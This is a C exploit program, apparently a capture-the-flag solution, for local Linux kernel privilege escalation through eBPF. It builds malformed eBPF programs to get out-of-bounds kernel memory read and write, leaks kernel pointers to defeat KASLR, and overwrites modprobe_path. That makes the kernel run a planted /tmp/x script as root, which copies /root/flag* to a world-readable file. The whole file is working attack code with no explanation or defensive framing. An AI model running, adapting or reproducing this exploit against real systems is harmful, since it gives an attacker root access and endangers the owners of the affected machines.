#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    printf("=== eBPF Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] Map fd: %d\n", mfd);

    // Setup modprobe trigger first
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/flag* > /tmp/f' >> /tmp/x");
    system("echo 'chmod 777 /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    // Find kernel pointers
    printf("[*] Scanning...\n");
    uint64_t kptr = 0, heap_ptr = 0;
    int64_t kptr_off = 0, heap_off = 0;

    // Quick scan for key offsets
    int64_t offsets[] = {0x100, 0x108, 0x110, 0x118, 0x120, 0x128, 0x130, 0x138,
                         0x140, 0x148, 0x150, 0x158, 0x160, 0x168, 0x170, 0x178,
                         0x180, 0x188, 0x190, 0x198, 0x1a0, 0x1a8, 0x1b0, 0x1b8,
                         0x1c0, 0x1c8, 0x1d0, 0x1d8, 0x1e0, 0x1e8, 0x1f0, 0x1f8,
                         0x200, 0x208, 0x210, 0x218, 0x220, 0x228, 0x230, 0x238};

    for (int i = 0; i < sizeof(offsets)/sizeof(offsets[0]); i++) {
        uint64_t v = arb_read(offsets[i]);
        if (v == 0) continue;

        // Kernel text: 0xffffffff8xxxxxxx - 0xffffffffbxxxxxxx
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80 && ((v >> 24) & 0xff) <= 0xbf) {
            if (kptr == 0) {
                kptr = v;
                kptr_off = offsets[i];
                printf("[+] K: 0x%lx @ +0x%lx\n", v, offsets[i]);
            }
        }
        // Heap: 0xffff8xxx or 0xffff9xxx
        if ((v >> 44) == 0xffff8 || (v >> 44) == 0xffff9) {
            if (heap_ptr == 0) {
                heap_ptr = v;
                heap_off = offsets[i];
                printf("[+] H: 0x%lx @ +0x%lx\n", v, offsets[i]);
            }
        }
    }

    if (!kptr) {
        printf("[-] No kptr\n");
        return 1;
    }
    if (!heap_ptr) {
        printf("[-] No heap\n");
        heap_ptr = 0xffff900000000000ULL;
    }

    // Calculate kernel base (align to 2MB for KASLR)
    uint64_t kbase = (kptr - 0x136b960) & ~0x1fffffULL;
    printf("[*] kbase: 0x%lx\n", kbase);

    // Estimate our map_value location from heap pointer
    uint64_t map_val = heap_ptr & ~0xfffULL;
    printf("[*] map_val ~0x%lx\n", map_val);

    // Try modprobe_path offsets
    uint64_t mp_off[] = {0x1c78d40, 0x1c78d00, 0x1c70000, 0x1c80000, 0x1c90000,
                         0x1ca0000, 0x1cb0000, 0x1d78d40, 0x1e78d40};

    for (int i = 0; i < sizeof(mp_off)/sizeof(mp_off[0]); i++) {
        uint64_t mp_addr = kbase + mp_off[i];
        int64_t offset = (int64_t)(mp_addr - map_val);

        uint64_t cur = arb_read(offset);
        char *c = (char*)&cur;

        if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
            printf("[+] Found @ 0x%lx: %.8s\n", mp_off[i], c);

            // Write /tmp/x
            uint64_t new_path = 0x0000782f706d742fULL;
            arb_write(offset, new_path);

            printf("[*] Triggering...\n");
            system("/tmp/pwn 2>/dev/null");
            sleep(1);

            printf("[*] Result:\n");
            system("cat /tmp/f 2>/dev/null");
            system("cat /root/flag* 2>/dev/null");
            break;
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'No flag'");
    close(mfd);
    return 0;
}
